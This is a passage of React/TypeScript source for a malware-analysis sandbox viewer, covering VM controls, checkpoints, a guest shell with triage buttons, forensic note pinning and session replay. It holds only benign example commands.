    hasAutoSwitchedRef.current = switchKey;
    setViewMode('screen');
  }, [sessionId, connectionMode, session?.sample?.mimeType, session?.sample?.name]);

  // Ingest real-time terminal:output telemetry stream
  useEffect(() => {
    if (!events || events.length === 0) return;
    const newEntries: TerminalEntry[] = [];
    for (const ev of events) {
      const isTerminalEvent =
        ev.category === 'terminal' ||
        ev.type === 'terminal:output' ||
        (ev.action === 'output' && Boolean((ev as any).details?.stdout || (ev.target?.details as any)?.stdout));
      if (!isTerminalEvent) continue;

      const eventKey = ev.seq ? `seq_${ev.seq}` : `${ev.timestamp_ns}_${ev.action}`;
      if (ingestedEventSeqsRef.current.has(eventKey)) continue;
      ingestedEventSeqsRef.current.add(eventKey);

      const details = ((ev.target?.details || (ev as any).details || {}) as Record<string, any>);
      const stdout = String(details.stdout ?? '');
      const stderr = String(details.stderr ?? '');
      const exitCode = typeof details.exit_code === 'number' ? details.exit_code : null;
      const command = String(details.command || ev.actor?.cmdline || ev.actor?.exe || sampleName);

      if (!stdout && !stderr && exitCode === null) continue;

      newEntries.push({
        id: `term_ev_${eventKey}`,
        command,
        exitCode,
        stdout,
        stderr,
        timestamp: ev.timestamp_iso
          ? new Date(ev.timestamp_iso).toLocaleTimeString()
          : new Date().toLocaleTimeString(),
      });
    }

    if (newEntries.length > 0) {
      setTerminalEntries((prev) => [...prev, ...newEntries]);
    }
  }, [events, sampleName]);

  const showToast = useCallback((msg: string, ms = 2800) => {
    setToastMessage(msg);
    window.setTimeout(() => setToastMessage(null), ms);
  }, []);

  useEffect(() => {
    if (!sessionId || sessionId === 'standby' || connectionMode !== 'live_ws') {
      setIsHumanSimActive(false);
      return;
    }
    let isMounted = true;
    fetch(`/api/v1/sessions/${encodeURIComponent(sessionId)}/simulation/status`)
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (isMounted && data && typeof data.human_simulation === 'boolean') {
          setIsHumanSimActive(data.human_simulation);
        }
      })
      .catch(() => {});
    return () => {
      isMounted = false;
    };
  }, [sessionId, connectionMode]);

  const handleToggleHumanSimulation = async () => {
    if (!sessionId || sessionId === 'standby' || !isLiveMode) return;
    try {
      const res = await fetch(`/api/v1/sessions/${encodeURIComponent(sessionId)}/simulation/toggle`, {
        method: 'POST',
      });
      if (res.ok) {
        const data = await res.json();
        setIsHumanSimActive(Boolean(data.human_simulation));
        showToast(
          data.human_simulation
            ? '🤖 Anti-evasion human simulation enabled (mouse jitter & clicks via QMP)'
            : '🤖 Anti-evasion human simulation disabled'
        );
      }
    } catch {
      showToast('Failed to toggle human simulation', 3000);
    }
  };

  const postSessionControl = async (action: string, payload?: Record<string, unknown>) => {
    if (!sessionId || sessionId === 'standby') {
      throw new Error('Controls require an active live microVM session.');
    }
    const body = { action, ...payload };
    const res = await fetch(`/api/v1/sessions/${encodeURIComponent(sessionId)}/control`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok) {
      throw new Error(data?.detail || `Hypervisor control failed (${res.status})`);
    }
    return data;
  };

  const handleTogglePause = async () => {
    if (!isLiveMode || isControlBusy) return;
    setIsControlBusy(true);
    const nextPaused = !isPaused;
    try {
      const data = await postSessionControl(nextPaused ? 'pause' : 'resume');
      const confirmed = Boolean(data?.is_paused ?? nextPaused);
      setIsPaused(confirmed);
      onPausedChange?.(confirmed);
      showToast(confirmed ? 'VM execution paused (QMP stop)' : 'VM execution resumed (QMP cont)');
    } catch (err: any) {
      showToast(err?.message || 'Failed to toggle VM pause state', 3500);
    } finally {
      setIsControlBusy(false);
    }
  };

  const handleSaveCheckpoint = async () => {
    if (!sessionId || sessionId === 'standby' || isControlBusy) return;
    setIsControlBusy(true);
    const tag = `snap_${checkpoints.length + 1}`;
    const t0 = performance.now();
    try {
      const res = await fetch(`/api/v1/sessions/${sessionId}/checkpoint`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: tag }),
      });
      const t1 = performance.now();
      const elapsed = Math.round(t1 - t0);
      if (res.ok) {
        const data = await res.json();
        if (Array.isArray(data?.checkpoints)) {
          setCheckpoints(data.checkpoints);
        } else {
          setCheckpoints((prev) => [...prev, { tag: data?.tag || tag }]);
        }
        showToast(`COW Snapshot "${data?.tag || tag}" created in ${data?.elapsed_ms || elapsed}ms!`);
      } else {
        const data = await postSessionControl('checkpoint/save', { tag });
        setCheckpoints((prev) => [...prev, { tag: data?.tag || tag }]);
        showToast(`Saved VM checkpoint "${data?.tag || tag}" in ${elapsed}ms`);
      }
    } catch (err: any) {
      showToast(err?.message || 'Checkpoint save failed', 3500);
    } finally {
      setIsControlBusy(false);
    }
  };

  const handleRevertCheckpoint = async () => {
    if (!sessionId || sessionId === 'standby' || isControlBusy) return;
    const latestTag = checkpoints[checkpoints.length - 1]?.tag || 'snap_1';
    setIsControlBusy(true);
    const t0 = performance.now();
    try {
      const res = await fetch(`/api/v1/sessions/${sessionId}/revert`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ checkpoint_id: latestTag }),
      });
      const t1 = performance.now();
      const elapsed = Math.round(t1 - t0);
      if (res.ok) {
        const data = await res.json();
        setIsPaused(false);
        onPausedChange?.(false);
        connectRFB();
        showToast(`Reverted VM state to "${latestTag}" in ${data?.elapsed_ms || elapsed}ms!`);
      } else {
        await postSessionControl('checkpoint/revert', { tag: latestTag });
        setIsPaused(false);
        onPausedChange?.(false);
        connectRFB();
        showToast(`Reverted VM to checkpoint "${latestTag}" in ${elapsed}ms`);
      }
    } catch (err: any) {
      showToast(err?.message || 'Checkpoint revert failed', 3500);
    } finally {
      setIsControlBusy(false);
    }
  };

  const handleRebootVm = async () => {
    if (!isLiveMode || isControlBusy) return;
    setIsControlBusy(true);
    try {
      await postSessionControl('restart');
      setIsPaused(false);
      onPausedChange?.(false);
      connectRFB();
      showToast('Hardware system_reset issued to live guest VM');
    } catch (err: any) {
      showToast(err?.message || 'VM reboot failed', 3500);
    } finally {
      setIsControlBusy(false);
    }
  };

  const handleExecCommand = async (e?: React.FormEvent) => {
    e?.preventDefault();
    const command = cmdInput.trim();
    if (!command || !isLiveMode || isExecRunning || !sessionId) return;
    setIsExecRunning(true);
    setCmdInput('');
    const id = `cmd_${Date.now()}_${Math.random().toString(16).slice(2, 6)}`;
    const timestamp = new Date().toLocaleTimeString();
    try {
      const data = await postSessionControl('exec', { command, timeout_sec: 15 });
      setTerminalEntries((prev) => [
        ...prev,
        {
          id,
          command,
          exitCode: typeof data?.exit_code === 'number' ? data.exit_code : 0,
          stdout: data?.stdout || '',
          stderr: data?.stderr || '',
          timestamp,
        },
      ]);
    } catch (err: any) {
      setTerminalEntries((prev) => [
        ...prev,
        {
          id,
          command,
          exitCode: null,
          stdout: '',
          stderr: '',
          error: err?.message || 'Guest shell execution failed',
          timestamp,
        },
      ]);
    } finally {
      setIsExecRunning(false);
    }
  };

  const handleQuickTriage = async (command: string) => {
    if (!command || !isLiveMode || isExecRunning || !sessionId) return;
    setIsExecRunning(true);
    const id = `triage_${Date.now()}_${Math.random().toString(16).slice(2, 6)}`;
    const timestamp = new Date().toLocaleTimeString();
    try {
      const data = await postSessionControl('exec', { command, timeout_sec: 15 });
      setTerminalEntries((prev) => [
        ...prev,
        {
          id,
          command,
          exitCode: typeof data?.exit_code === 'number' ? data.exit_code : 0,
          stdout: data?.stdout || '',
          stderr: data?.stderr || '',
          timestamp,
        },
      ]);
    } catch (err: any) {
      setTerminalEntries((prev) => [
        ...prev,
        {
          id,
          command,
          exitCode: null,
          stdout: '',
          stderr: '',
          error: err?.message || 'Quick triage command failed',
          timestamp,
        },
      ]);
    } finally {
      setIsExecRunning(false);
    }
  };

  return (
    <div className="relative flex flex-col h-full overflow-hidden bg-[#0F172A] border border-slate-800/80 rounded-xl shadow-xl">
      {/* Deck Header */}
      <div className="h-9 px-2.5 border-b border-slate-800 flex items-center justify-between gap-2 bg-[#080C14]/95 shrink-0">
        <div className="flex items-center gap-2 min-w-0">
          <div className="p-1 rounded bg-indigo-500/10 text-indigo-400 shrink-0">
            {viewMode === 'screen' ? <Monitor className="h-3.5 w-3.5" /> : <Terminal className="h-3.5 w-3.5" />}
          </div>
          <span className="hidden xl:inline font-semibold text-[11px] tracking-tight text-primary shrink-0">
            VM VIEWPORT
          </span>
          <div
            role="tablist"
            aria-label="Guest viewport mode"
            className="flex items-center bg-[#071524] border border-[#143554] rounded p-0.5 shrink-0"
          >
            <button
              type="button"
              role="tab"
              aria-selected={viewMode === 'screen'}
              onClick={() => setViewMode('screen')}
              className={`px-2 py-0.5 text-[10px] font-mono rounded transition-colors cursor-pointer whitespace-nowrap ${
                viewMode === 'screen'
                  ? 'bg-cyan-500/20 text-cyan-300 border border-cyan-500/40 font-semibold'
                  : 'text-slate-400 hover:text-slate-200 border border-transparent'
              }`}
            >
              Screen (noVNC)
            </button>
            <button
              type="button"
              role="tab"
              aria-selected={viewMode === 'terminal'}
              onClick={() => setViewMode('terminal')}
              className={`px-2 py-0.5 text-[10px] font-mono rounded transition-colors cursor-pointer whitespace-nowrap ${
                viewMode === 'terminal'
                  ? 'bg-cyan-500/20 text-cyan-300 border border-cyan-500/40 font-semibold'
                  : 'text-slate-400 hover:text-slate-200 border border-transparent'
              }`}
            >
              Terminal (Guest Shell)
            </button>
          </div>
          {(networkMode === 'controlled_egress' || (!isAirGapped && networkMode !== 'offline')) && (
            <span
              className="hidden sm:inline-flex items-center gap-1 text-[9.5px] px-1.5 py-0.5 rounded font-mono font-bold bg-amber-500/20 text-amber-300 border border-amber-500/50 shrink-0 whitespace-nowrap"
              title="Controlled Egress Enabled"
            >
              CONTROLLED EGRESS
            </span>
          )}
        </div>

        {/* Viewport Meta & Status */}
        <div className="flex items-center gap-2 text-xs font-mono shrink-0">
          {viewMode === 'screen' && isLiveMode && (
            <button
              type="button"
              onClick={() => setShowQuickCmdDrawer((prev) => !prev)}
              className={`px-2 py-0.5 text-[10px] font-mono rounded flex items-center gap-1 transition-colors cursor-pointer shrink-0 whitespace-nowrap ${
                showQuickCmdDrawer
                  ? 'bg-cyan-500/25 text-cyan-300 border border-cyan-400 font-bold shadow-sm shadow-cyan-500/20'
                  : 'bg-slate-800/80 text-slate-300 hover:text-white border border-slate-700 hover:border-slate-600'
              }`}
              title="Toggle in-screen interactive quick command drawer"
            >
              <Keyboard className="w-3 h-3 text-cyan-400" />
              <span>Quick Command</span>
            </button>
          )}
          {sessionId && sessionId !== 'standby' && (
            <div className="relative shrink-0" ref={pinNoteRef}>
              <button
                id="btn-cockpit-pin-note"
                type="button"
                onClick={() => {
                  setPinNoteError(null);
                  setShowPinNotePopover((prev) => !prev);
                }}
                className={`px-2 py-0.5 text-[10px] font-mono rounded flex items-center gap-1 transition-colors cursor-pointer whitespace-nowrap ${
                  showPinNotePopover
                    ? 'bg-amber-500/25 text-amber-200 border border-amber-400 font-bold'
                    : 'bg-slate-800/80 text-slate-200 hover:text-amber-300 border border-slate-700 hover:border-amber-500/50'
                }`}
                title={`Pin timestamped forensic observation @ T+${currentNoteAnchorSec.toFixed(1)}s`}
              >
                <Bookmark className="w-3 h-3 text-amber-400" />
                <span>Pin Note</span>
                {pinnedNotes.length > 0 && (
                  <span
                    id="badge-pinned-notes-count"
                    className="px-1 py-0 rounded bg-amber-500/25 text-amber-300 border border-amber-500/40 text-[9px] font-bold"
                  >
                    {pinnedNotes.length}
                  </span>
                )}
              </button>

              {showPinNotePopover && (
                <div
                  id="popover-pin-note"
                  className="absolute right-0 top-full mt-1.5 w-80 bg-[#040b15] border border-amber-500/40 rounded-xl shadow-2xl p-3 z-50 text-xs font-sans text-slate-200"
                >
                  <div className="flex items-center justify-between pb-2 mb-2 border-b border-slate-800">
                    <div className="flex items-center gap-1.5 font-mono text-[11px] font-bold text-amber-300">
                      <Bookmark className="w-3.5 h-3.5" />
                      <span>Pin Forensic Note</span>
                    </div>
                    <span className="px-1.5 py-0.5 rounded bg-cyan-950/70 border border-cyan-500/40 text-cyan-300 font-mono text-[10px] font-bold">
                      T+{currentNoteAnchorSec.toFixed(1)}s
                    </span>
                  </div>

                  <form onSubmit={handleCreatePinnedNote} className="space-y-2">
                    <div>
                      <input
                        id="input-pin-note-title"
                        type="text"
                        value={pinNoteTitle}
                        onChange={(e) => setPinNoteTitle(e.target.value)}
                        placeholder="Observation title (e.g. C2 beacon spike)..."
                        className="w-full bg-[#071321] border border-[#143554] focus:border-amber-400 rounded px-2 py-1 text-[11px] text-white placeholder:text-slate-500 outline-none"
                      />
                    </div>
                    <div className="grid grid-cols-2 gap-1.5">
                      <select
                        id="select-pin-note-severity"
                        value={pinNoteSeverity}
                        onChange={(e) => setPinNoteSeverity(e.target.value as any)}
                        className="bg-[#071321] border border-[#143554] rounded px-2 py-1 text-[11px] text-slate-200 font-mono outline-none"
                      >
                        <option value="critical">CRITICAL</option>
                        <option value="high">HIGH</option>
                        <option value="medium">MEDIUM</option>
                        <option value="info">INFO</option>
                      </select>
                      <input
                        id="input-pin-note-tags"
                        type="text"
                        value={pinNoteTags}
                        onChange={(e) => setPinNoteTags(e.target.value)}
                        placeholder="tags (comma-sep)"
                        className="bg-[#071321] border border-[#143554] rounded px-2 py-1 text-[11px] text-slate-300 font-mono placeholder:text-slate-500 outline-none"
                      />
                    </div>
                    <textarea
                      id="input-pin-note-content"
                      rows={2}
                      value={pinNoteContent}
                      onChange={(e) => setPinNoteContent(e.target.value)}
                      placeholder="What happened at this timestamp or keyframe?"
                      className="w-full bg-[#071321] border border-[#143554] focus:border-amber-400 rounded px-2 py-1 text-[11px] text-slate-200 placeholder:text-slate-500 outline-none resize-none"
                    />
                    {pinNoteError && (
                      <div className="text-[10.5px] text-rose-400 font-mono">{pinNoteError}</div>
                    )}
                    <div className="flex items-center justify-end gap-1.5">
                      <button
                        type="button"
                        onClick={() => setShowPinNotePopover(false)}
                        className="px-2 py-1 text-[10.5px] text-slate-400 hover:text-white rounded hover:bg-slate-800 cursor-pointer"
                      >
                        Cancel
                      </button>
                      <button
                        id="btn-submit-pin-note"
                        type="submit"
                        disabled={isSavingPinNote}
                        className="px-2.5 py-1 text-[10.5px] font-mono font-bold bg-amber-500/20 hover:bg-amber-500/35 text-amber-200 border border-amber-500/50 rounded cursor-pointer disabled:opacity-50"
                      >
                        {isSavingPinNote ? 'Saving...' : `Pin @ T+${currentNoteAnchorSec.toFixed(1)}s`}
                      </button>
                    </div>
                  </form>

                  {pinnedNotes.length > 0 && (
                    <div className="mt-2.5 pt-2 border-t border-slate-800/90 space-y-1 max-h-28 overflow-y-auto">
                      <div className="text-[9.5px] font-mono uppercase text-slate-400">
                        Pinned Notes ({pinnedNotes.length})
                      </div>
                      {pinnedNotes.slice(0, 5).map((n) => (
                        <div
                          key={n.id}
                          className="p-1.5 rounded bg-[#071321] border border-slate-800 flex items-center justify-between gap-2 text-[10px]"
                        >
                          <span className="truncate text-slate-200 font-medium">{n.title}</span>
                          <span className="shrink-0 font-mono text-cyan-300">
                            {n.timestamp_anchor || 'T+0.0s'}
                          </span>
                        </div>
                      ))}
                    </div>
                  )}
                </div>
              )}
            </div>
          )}
          <div
            className="flex items-center gap-1.5 text-faint shrink-0 whitespace-nowrap"
            title={displayVncUrl ? `RFB Endpoint: ${displayVncUrl}` : undefined}
          >
            <span
              className={`w-2 h-2 rounded-full ${
                timeTravelTime !== null
                  ? 'bg-purple-400 animate-pulse'
                  : isPaused && isLiveMode
                  ? 'bg-amber-400 animate-pulse'
                  : connectionStatus === 'connected'
                  ? 'bg-emerald-400 shadow-sm shadow-emerald-400/50'
                  : connectionStatus === 'connecting'
                  ? 'bg-amber-400 animate-pulse'
                  : 'bg-slate-600'
              }`}
            />
            <span
              className={`text-[10.5px] ${
                isPaused && isLiveMode ? 'text-amber-300 font-bold' : 'text-muted'
              }`}
            >
              {timeTravelTime !== null
                ? 'TIMETRAVEL'
                : isPaused && isLiveMode
                ? 'PAUSED'
                : connectionStatus === 'connected'
                ? 'RFB LIVE'
                : connectionStatus === 'connecting'
                ? 'CONNECTING'
                : 'STANDBY'}
            </span>
          </div>
        </div>
      </div>

      {/* In-Flight T-30s Auto-Teardown Warning Banner */}
      {showTeardownWarning && (
        <div
          id="teardown-warning-banner"
          className="absolute top-11 left-1/2 -translate-x-1/2 z-50 bg-amber-950/95 border-2 border-amber-500/90 shadow-[0_0_24px_rgba(245,158,11,0.5)] rounded-xl px-4 py-2 flex items-center gap-3 font-mono text-xs text-amber-200 animate-pulse backdrop-blur-md select-none"
        >
          <span className="text-base shrink-0">⚠️</span>
          <div className="shrink-0">
            <span className="font-bold text-amber-100">Warning:</span> Analysis session expires in{' '}
            <strong className="text-amber-300 font-black text-sm">{timeRemainingSec}s</strong>! Click [+120s] to keep VM alive.
          </div>
          <div className="flex items-center gap-1.5 shrink-0">
            <button
              id="btn-extend-120s"
              type="button"
              onClick={(e) => {
                e.stopPropagation();
                onExtendTime(120);
              }}
              className="px-2.5 py-1 rounded bg-amber-500/30 hover:bg-amber-500/50 border border-amber-400 text-amber-100 font-bold text-[11px] transition-colors cursor-pointer flex items-center gap-1 shadow-sm"
              title="Add +120s countdown extension"
            >
              <span>⏳ +120s</span>
            </button>
            <button
              id="btn-switch-manual-stop"
              type="button"
              onClick={(e) => {
                e.stopPropagation();
                if (onSwitchToManualStop) {
                  onSwitchToManualStop();
                } else if (ctxSwitchToManual) {
                  ctxSwitchToManual();
                }
              }}
              className="px-2.5 py-1 rounded bg-emerald-950/90 hover:bg-emerald-900 border border-emerald-500 text-emerald-300 font-bold text-[11px] transition-colors cursor-pointer flex items-center gap-1 shadow-sm"
              title="Disable auto-teardown and run indefinitely until killed"
            >
              <span>♾️ Switch to Manual Stop</span>
            </button>
            <button
              id="btn-warning-terminate"
              type="button"
              onClick={(e) => {
                e.stopPropagation();
                if (onTerminate) {
                  onTerminate();
                } else if (onPanic) {
                  onPanic();
                } else if (terminateSession) {
                  terminateSession();
                }
              }}
              className="px-2 py-1 rounded bg-rose-950/80 hover:bg-rose-900 border border-rose-500/60 text-rose-300 font-semibold text-[11px] transition-colors cursor-pointer"
              title="Immediately terminate session"
            >
              <span>🛑 Terminate Now</span>
            </button>
          </div>
        </div>
      )}

      {/* Interactive Guest Shell Panel (when Terminal tab active) */}
      {viewMode === 'terminal' && (
        <div className="relative flex-1 bg-[#050d17] text-slate-200 font-mono flex flex-col overflow-hidden">
          {!isLiveMode ? (
            <div className="px-4 py-2.5 bg-amber-500/10 border-b border-amber-500/30 text-amber-200 text-xs flex items-center gap-2 shrink-0">
              <AlertCircle className="w-4 h-4 text-amber-400 shrink-0" />
              <span>
                Read-only mode: Guest shell execution over VirtIO is available only while a live microVM session is running.
              </span>
            </div>
          ) : (
            <div className="px-3 py-1.5 bg-[#071524] border-b border-[#143554] text-[10.5px] text-cyan-300 flex items-center justify-between shrink-0">
              <span>VirtIO Guest Shell Connected ({osProfile || 'guest'})</span>
              <button
                type="button"
                onClick={() => setTerminalEntries([])}
                className="text-slate-400 hover:text-white cursor-pointer text-[10px]"
              >
                Clear output
              </button>
            </div>
          )}

          <div className="flex-1 overflow-y-auto p-3 space-y-2.5 text-xs leading-relaxed">
            {terminalEntries.length === 0 ? (
              <div className="text-slate-500 text-[11px] py-4 text-center">
                {isLiveMode
                  ? 'Enter a command below to execute inside the live sandboxed guest via VirtIO.'
                  : 'No live hypervisor channel attached in Standby / Vault Replay.'}
              </div>
            ) : (
              terminalEntries.map((entry) => (
                <div
                  key={entry.id}
                  className="bg-[#081523] border border-[#143554]/80 rounded p-2 space-y-1"
                >
                  <div className="flex items-center justify-between text-[11px]">
                    <span className="text-cyan-300 font-bold">$ {entry.command}</span>
                    <span className="text-[10px] text-slate-400">
                      {entry.error
                        ? 'ERROR'
                        : `exit ${entry.exitCode ?? 0} · ${entry.timestamp}`}
                    </span>
                  </div>
                  {entry.stdout && (
                    <pre className="text-emerald-200 whitespace-pre-wrap break-all text-[11px] font-mono">
                      {renderAnsiText(entry.stdout)}
                    </pre>
                  )}
                  {entry.stderr && (
                    <pre className="text-rose-300 whitespace-pre-wrap break-all text-[11px] font-mono">
                      {renderAnsiText(entry.stderr)}
                    </pre>
                  )}
                  {entry.error && (
                    <div className="text-rose-400 text-[11px] font-mono">{entry.error}</div>
                  )}
                </div>
              ))
            )}
            <div ref={terminalEndRef} />
          </div>

          {/* Quick Triage Actions Bar */}
          <div className="px-2.5 py-1.5 bg-[#081523] border-t border-[#143554] flex items-center gap-1.5 overflow-x-auto no-scrollbar shrink-0">
            <span className="text-[10px] text-slate-400 uppercase font-semibold shrink-0 mr-1 flex items-center gap-1">
              ⚡ Triage:
            </span>
            {triageActions.map((action) => (
              <button
                key={action.label}
                type="button"
                disabled={!isLiveMode || isExecRunning}
                onClick={() => handleQuickTriage(action.cmd)}
                title={`Execute: ${action.cmd}`}
                className="px-2 py-0.5 text-[10.5px] font-mono rounded bg-slate-800 hover:bg-slate-700 text-slate-200 hover:text-cyan-300 border border-slate-700 hover:border-cyan-500/50 transition-colors whitespace-nowrap cursor-pointer disabled:opacity-40 disabled:cursor-not-allowed shrink-0"
              >
                {action.label}
              </button>
            ))}
          </div>

          <form
            onSubmit={handleExecCommand}
            className="p-2 bg-[#071524] border-t border-[#143554] flex items-center gap-2 shrink-0"
          >
            <span className="text-cyan-400 font-bold text-xs">$</span>
            <input
              type="text"
              value={cmdInput}
              onChange={(e) => setCmdInput(e.target.value)}
              disabled={!isLiveMode || isExecRunning}
              placeholder={
                isLiveMode
                  ? isWindows
                    ? 'Enter PowerShell command (e.g. Get-Process)...'
                    : 'Enter guest shell command (e.g. ps aux, id, netstat -tunap)...'
                  : 'Read-only (unavailable without a live VM session)'
              }
              className="flex-1 bg-[#040c14] border border-[#143554] focus:border-cyan-500 rounded px-2.5 py-1 text-xs text-slate-100 placeholder:text-slate-500 outline-none disabled:opacity-50 disabled:cursor-not-allowed"
            />
            <button
              type="submit"
              disabled={!isLiveMode || isExecRunning || !cmdInput.trim()}
              title={!isLiveMode ? 'Available only during live VM detonation' : 'Execute command inside guest'}
              className="px-3 py-1 rounded bg-cyan-600 hover:bg-cyan-500 text-white font-semibold text-[11px] cursor-pointer disabled:opacity-40 disabled:cursor-not-allowed"
            >
              {isExecRunning ? 'Running...' : 'Run'}
            </button>
          </form>
        </div>
      )}

      {/* Main Canvas Viewport Area (kept mounted with real geometry even when Terminal tab active) */}
      <div className="relative flex-1 min-h-0 flex flex-col overflow-hidden bg-black">
      <div
        className={
          viewMode === 'screen'
            ? `relative flex-1 bg-black select-none cursor-default ${
                scaleMode === 'fit'
                  ? 'overflow-hidden flex items-center justify-center'
                  : 'overflow-auto flex items-start justify-start custom-scrollbar'
              }`
            : 'absolute inset-0 opacity-0 pointer-events-none -z-10 overflow-hidden'
        }
        onDragOver={handleDragOver}
        onDragLeave={handleDragLeave}
        onDrop={handleDrop}
        onClick={() => {
          if (rfbRef.current && connectionStatus === 'connected') {
            rfbRef.current.focus();
          }
        }}
      >
        {/* Drag & Drop Injection Overlay */}
        {isDragging && (
          <div
            id="vnc-drag-drop-overlay"
            className="absolute inset-0 z-40 bg-[#061426]/90 backdrop-blur-sm border-2 border-dashed border-cyan-400 flex flex-col items-center justify-center gap-3 animate-in fade-in duration-150 pointer-events-none"
          >
            <div className="p-4 rounded-2xl bg-cyan-500/20 border border-cyan-400/40 text-cyan-300 animate-bounce">
              <UploadCloud className="h-10 w-10" />
            </div>
            <div className="text-center font-mono">
              <div className="text-base font-bold text-white">Drop to Push File Directly to Guest Desktop</div>
              <div className="text-xs text-cyan-300 mt-1">
                Zero-Click Desktop Injector → {osProfile && osProfile.toLowerCase().includes('win') ? 'C:\\Users\\analyst\\Desktop\\' : '/root/Desktop/'}
              </div>
            </div>
          </div>
        )}

        {/* Temporary Injection Toast */}
        {toastMessage && (
          <div
            id="vnc-injection-toast"
            className="absolute top-4 left-1/2 -translate-x-1/2 z-50 flex items-center gap-2 px-3.5 py-2 rounded-xl bg-[#071524]/95 border border-cyan-500/60 shadow-2xl text-xs font-mono text-cyan-200 animate-in fade-in slide-in-from-top-2 duration-200 backdrop-blur-md"
          >
            <CheckCircle2 className="h-4 w-4 text-emerald-400 shrink-0" />
            <span>{toastMessage}</span>
          </div>
        )}

        {/* Real noVNC mount container */}
        <div
          ref={containerRef}
          className={
            scaleMode === 'fit'
              ? 'w-full h-full flex items-center justify-center [&>canvas]:max-w-full [&>canvas]:max-h-full [&>canvas]:object-contain'
              : 'min-w-full min-h-full flex items-center justify-center [&>canvas]:max-w-none [&>canvas]:max-h-none [&>canvas]:shrink-0'
          }
        />

        {/* Archived Session Replay & Keyframe Replay Overlay */}
        {isArchivedReplay && (
          <div className="absolute inset-0 z-30 flex items-center justify-center bg-black/95 overflow-hidden">
            {/* Keyframe Visual or Historical Session Screenshot */}
            {activeKeyframe && (activeKeyframe.data_uri || activeKeyframe.data_url) ? (
              <img
                src={activeKeyframe.data_uri || activeKeyframe.data_url}
                alt={activeKeyframe.label || 'Historical Keyframe'}
                className={`w-full h-full ${scaleMode === 'fit' ? 'object-contain' : 'object-none overflow-auto'} pointer-events-none select-none`}
              />
            ) : sessionId && sessionId !== 'standby' && !screenshotLoadFailed ? (
              <img
                id="vnc-archived-screenshot"
                src={`/api/v1/sessions/${encodeURIComponent(sessionId)}/screenshot`}
                alt={`Historical desktop snapshot for ${sessionId}`}
                onError={() => setScreenshotLoadFailed(true)}
                className={`w-full h-full ${scaleMode === 'fit' ? 'object-contain' : 'object-none overflow-auto'} pointer-events-none select-none`}
              />
            ) : (
              <div className="text-slate-400 font-mono text-xs flex flex-col items-center gap-2">
                <Camera className="h-8 w-8 text-cyan-400 animate-pulse" />
                <span className="font-bold text-white">Archived Session Replay</span>
                <span className="text-slate-500 text-[11px]">
                  Frame {activeKeyframe ? `T+${activeKeyframe.relative_sec.toFixed(1)}s` : 'Recording Ready'}
                </span>
              </div>
            )}

            {/* Top Watermark & Return-to-Live Pill */}
            <div className="absolute top-3 left-3 right-3 flex items-center justify-between pointer-events-auto">
              <div className="flex items-center gap-2 px-3 py-1.5 rounded-xl bg-slate-950/90 backdrop-blur-md border border-[#00b4d8]/50 text-cyan-200 text-xs font-mono shadow-2xl">
                <Camera className="h-3.5 w-3.5 text-[#00b4d8] animate-pulse" />
                <span className="font-bold text-white tracking-wide">
                  {connectionMode === 'demo' ? 'ARCHIVED SESSION REPLAY' : 'KEYFRAME REPLAY'}
                </span>
                <span className="text-slate-600">|</span>
                <span className="text-cyan-300 font-bold">
                  T+{activeKeyframe ? activeKeyframe.relative_sec.toFixed(1) : '0.0'}s
                </span>
                {activeKeyframe?.label && (
                  <span className="hidden sm:inline text-slate-400 font-normal">({activeKeyframe.label})</span>
                )}
              </div>

              <div className="flex items-center gap-2">
                <button
                  type="button"
                  onClick={toggleScaleMode}
                  className="px-2.5 py-1.5 rounded-xl bg-slate-900/90 hover:bg-slate-800 border border-slate-700 text-slate-200 text-xs font-mono font-medium shadow-lg transition-all"
                  title={scaleMode === 'fit' ? 'Switch to 1:1 Native Resolution' : 'Switch to Fit to Screen'}
                >
                  {scaleMode === 'fit' ? '📐 Fit' : '🔍 1:1'}
                </button>
                {onReturnToLive && timeTravelTime !== null && connectionMode === 'live_ws' && (
                  <button
                    onClick={onReturnToLive}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded-xl bg-emerald-600 hover:bg-emerald-500 text-white text-xs font-mono font-bold shadow-xl transition-all"
                    title="Resume live RFB console"
                  >
                    <Wifi className="h-3.5 w-3.5" />
                    <span>Resume Live View</span>
                  </button>
                )}
              </div>
            </div>

            {/* Bottom Scrub Position Watermark */}
            <div className="absolute bottom-3 right-3 px-2.5 py-1 rounded-lg bg-black/80 backdrop-blur-md border border-slate-800 text-[11px] font-mono text-slate-400">
              Scrub Position: <span className="text-cyan-400 font-bold">T+{(timeTravelTime !== null ? timeTravelTime : (activeKeyframe?.relative_sec || 0)).toFixed(1)}s</span>
            </div>
          </div>
        )}

        {/* State: Disconnected / Standby -> Authentic Sandbox Ready Desktop & Launchpad */}
        {!isArchivedReplay && (connectionStatus === 'disconnected' || sessionId === 'standby') && (
          <div className="absolute inset-0 flex flex-col overflow-hidden z-10 select-none bg-[#071321]">
            <div className="flex-1 w-full h-full relative flex flex-col items-center justify-center p-6 bg-[radial-gradient(ellipse_at_center,_var(--tw-gradient-stops))] from-[#0d2238] via-[#081525] to-[#040b13]">
              {/* Target OS Badge */}
              <div className="flex items-center gap-2 mb-3 px-3 py-1 rounded-full bg-[#00b4d8]/10 border border-[#00b4d8]/30 text-[#00b4d8] text-xs font-mono font-bold tracking-wide">
                <span className="w-2 h-2 rounded-full bg-emerald-400 animate-pulse" />
                <span>
                  {osProfile?.toLowerCase().includes('ubuntu')
                    ? 'Ubuntu 24.04 LTS'
                    : osProfile?.toLowerCase().includes('windows')
                    ? 'Windows 10 Pro 64-bit'
                    : 'Alpine Linux 3.19'}
                </span>
                <span className="text-slate-500">|</span>
                <span className="text-slate-300">Hypervisor Ready</span>
              </div>

              {/* Title & Subtitle */}
              <div className="text-center mb-6 max-w-md">
                <h3 className="text-lg font-bold text-white mb-1.5 font-sans tracking-tight">
                  MicroVM Execution Standby
                </h3>
                <p className="text-xs text-slate-400 leading-relaxed font-sans">
                  Air-gapped hypervisor sandbox is warm and ready. Detonate a verified test sample or submit any binary or URL for deep inspection.
                </p>
              </div>

              {/* 1-Click Launch Chips */}
              <div className="flex flex-col items-center gap-2 mb-6">
                <div className="text-[10px] uppercase font-mono tracking-wider text-slate-400 font-bold">
                  Quick Detonate Working Samples:
                </div>
